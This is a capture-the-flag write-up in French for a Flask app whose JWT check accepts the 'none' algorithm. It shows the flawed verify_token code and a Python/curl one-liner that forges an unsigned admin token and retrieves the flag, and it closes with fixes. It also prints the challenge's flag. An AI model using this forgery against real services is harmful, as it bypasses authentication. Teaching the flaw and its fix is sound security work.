# TokenGate — writeup

**Flag :** `HTL{alg_none_means_no_trust}`
**Catégorie :** web / JWT
**Fichiers :** `app.py`, `Dockerfile`

## Contexte

QuickBoard est un petit kanban Flask. La session est un JWT stocké dans le cookie
`qb_session`, signé en HS256 avec `QUICKBOARD_SECRET` (valeur par défaut
`s3rv3r-side-signing-key` si la variable d'environnement est absente).
`GET /admin/board` renvoie le flag si `claims["role"] == "admin"`.

## Vulnérabilité

`verify_token()` traite `alg` avant toute vérification :

```python
alg = header.get("alg")
if alg == "none":
    return payload          # aucune signature exigée
```

Le JWT est donc auto-décrit : un attaquant choisit l'algorithme et peut déclarer
`none`, ce qui transforme le token en simple JSON base64.

## Exploitation

1. Forger le header `{"alg":"none","typ":"JWT"}` et le payload
   `{"sub":"x","role":"admin"}`, encodés en base64url **sans padding**.
2. Signer « à vide » : la troisième partie du JWT est une chaîne vide
   (`header.payload.`).
3. Poser le cookie et appeler la route protégée :

```sh
TOKEN="$(python3 - <<'PY'
import base64, json
b64 = lambda o: base64.urlsafe_b64encode(json.dumps(o, separators=(',',':')).encode()).rstrip(b'=').decode()
print(b64({"alg":"none","typ":"JWT"}) + "." + b64({"sub":"x","role":"admin"}) + ".")
PY
)"
curl -s -b "qb_session=$TOKEN" http://HOST:8005/admin/board
```

La page admin rend le flag.

## Pourquoi ça marche

Le code accepte `alg:none` comme un mode valide au lieu de le rejeter, et ne
vérifie pas que l'algorithme annoncé correspond à celui attendu par le serveur.
C'est la variante « alg:none » de la confusion d'algorithme JWT : le client
contrôle la primitive de vérification.

## Correction

- Rejeter explicitement `none` (liste blanche d'algorithmes).
- Vérifier la signature **avant** de lire le payload utile.
- Utiliser un secret robuste, jamais une valeur par défaut dans le code.

## Vérification

`GET /admin/board` avec le cookie forgé renvoie `200` et
`HTL{alg_none_means_no_trust}`.
